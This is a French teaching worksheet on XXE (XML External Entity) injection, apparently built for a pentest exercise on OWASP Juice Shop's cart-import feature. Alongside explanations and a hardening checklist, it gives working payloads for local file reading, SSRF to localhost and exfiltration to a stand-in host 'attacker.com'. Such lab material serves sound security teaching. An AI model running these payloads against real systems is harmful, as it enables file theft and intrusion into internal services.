# 🧩 Contextualiser

## 🔍 Présentation de la vulnérabilité (description et principe)


Une **XXE (XML External Entity Injection)** est une vulnérabilité qui survient lorsqu’une application traite des données XML sans désactiver les fonctionnalités avancées du parseur XML (eXtensible Markup Language), notamment la résolution d’entités externes. 

> _**Zoom sur le XML**_
>
> Le XML est un métalangage de balisage, autrement dit, un moyen de formaliser du texte. Il est reconnaissable par son utilisation des chevrons et son extensibilité, permettant ainsi d’ajouter de nouvelles balises. Une entité est, globalement, l’équivalent XML d’une variable et permet de définir des > éléments que l’on pourra placer ensuite ailleurs dans le code.
>
> _**Exemple d'entité interne**_
> ```xml
> <?xml version="1.0"?> 
> <!DOCTYPE message [ <!ENTITY signature "Cordialement, L'équipe Support"> ]> 
> <message> 
>     <body>Merci pour votre message.</body> 
>     <footer>&signature;</footer> 
> </message>
> ```
> _**Exemple d'entité externe qui pointe vers une ressource distante**_
> ```xml
> <?xml version="1.0"?> 
> <!DOCTYPE note [ <!ENTITY externalText SYSTEM "http://example.com/message.txt"> ]> 
> <note> 
>      <title>Notification</title> 
>      <content>&externalText;</content> 
> </note>
> ```
> Lors du parsing, si les entités externes sont autorisées, le parseur va tenter de récupérer le contenu du fichier distant et l’insérer à la place de &externalText;.

C’est exactement ce mécanisme — parfaitement légitime dans certains usages XML — qui devient problématique lorsqu’il est activé dans des contextes où l’utilisateur contrôle le contenu XML.

Un attaquant peut alors injecter une entité XML pointant vers un fichier local, une ressource interne ou un service externe.  
Lorsque le parseur tente de résoudre cette entité, il peut notamment divulguer des informations sensibles ou interagir avec des systèmes internes.

---

## 📘 Cas où la vulnérabilité apparaît

Une faille XXE apparaît lorsqu’une application :

- accepte des fichiers XML fournis par l’utilisateur (via un upload par exemple ou un éditeur de texte)
- ne valide pas strictement la structure XML reçue    
- parse le contenu côté serveur  
- utilise un parseur XML avec une configuration par défaut (autorisation de la définition et de l'utilisation d'entités notamment externes)  

---

## 🎯 Impacts possibles en contexte réel

Une XXE peut permettre :

- la **divulgation (vol) de données confidentielles ou sensibles** comme la lecture de fichiers locaux (ex. `/etc/passwd`, logs, clés privées)  
- un **déni de service** par sur-sollicitation de l'application (bombes XML)  
- une **falsification des requêtes côté serveur (SSRF interne)** (scan de ports, accès à des services internes)  
- une **exfiltration de données** vers un serveur externe  
- une **exécution de code arbitraire** dans certains cas extrêmes  

---

# 🧭 Cartographier

Pour identifier une attaque XXE dans une application, il faut analyser :

- les fonctionnalités acceptant des **fichiers XML** (import/export, API SOAP…) 
- les réponses contenant des données provenant du XML soumis
- les messages d’erreur retournés par le parseur XML 
- les points de terminaison (endpoints) du backend qui parsent du XML  
- les bibliothèques utilisées pour le parsing   
- la présence de `DOCTYPE` dans les fichiers acceptés  

---

# 🧪 Tester / Observer / Analyser

## 📦 Structure générale d’un payload XXE

Un payload XXE contient généralement :

1. une déclaration `DOCTYPE`  
2. une entité externe `<!ENTITY xxe SYSTEM "file:///...">`  
3. une utilisation de cette entité dans un champ XML traité par l’application  

Exemple générique :

```xml
<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "file:///etc/hosts">
]>
<root>
  <data>&xxe;</data>
</root>
```

## 🧪 Payloads neutres (non dangereux)

1. Vérifier que le parseur accepte les DOCTYPE
```xml
<?xml version="1.0"?>
<!DOCTYPE test [ <!ENTITY harmless "Hello"> ]>
<test>&harmless;</test>
```
2. Vérifier la résolution d’entités internes
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY check "OK"> ]>
<foo>&check;</foo>
```

## 🚫 Payloads dangereux

1. Lecture de fichier local
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/hosts">
]>
<foo>&xxe;</foo>
```

2. SSRF interne
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://localhost:3000/admin">
]>
<foo>&xxe;</foo>
```

3. Exfiltration vers un serveur externe
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://attacker.com/?data=file:///etc/hosts">
]>
<foo>&xxe;</foo>
```

# ✅ Liste de vérification (optionnel)
[ ] Désactiver la résolution d’entités externes
[ ] Désactiver les déclarations DOCTYPE
[ ] Utiliser un parseur XML sécurisé
[ ] Valider strictement le schéma XML attendu
[ ] Filtrer les fichiers uploadés (MIME, extension, contenu)
[ ] Préférer des formats plus sûrs (JSON)
[ ] Isoler les traitements XML complexes dans une sandbox

# 🏱 Attendus du pentest

## 📣 Présentation du défi
[Récupération de données sensibles](https://pwning.owasp-juice.shop/companion-guide/latest/part2/xxe.html#_retrieve_the_content_of_cwindowssystem_ini_or_etcpasswd_from_the_server) : Retrieve the content of C:\Windows\system.ini or /etc/passwd from the server

Dans OWASP Juice Shop, la vulnérabilité apparaît dans la fonctionnalité d’**import de panier**, qui accepte un fichier XML mal validé.
Dans Juice Shop, l’impact principal est la **lecture de fichiers locaux**.
Dans Juice Shop, la cible est l’endpoint d’**import de panier**.

## 🏆 Résolution du défi
Déposer sur le dépôt moodle prévu à cet effet <NOM_DU_DEPOT> un compte rendu de l'activité de pentest précisant :
* 🔍 La démarche d’exploitation : pour chacun des défis relevés, indiquer les payloads utilisés et les résultats obtenus (avec preuves/captures)
* 🛡️ Les mesures de correction envisageables au niveau de code (ces dernières ne sont pas nécessairement implémentées)
* 📝 Un retour d’expérience : ce qui est à retenir
> Pour XXE, s'assurer d'avoir répondu au minimum aux questions suivantes :
> - 

# :books: Sources et pour aller plus loin :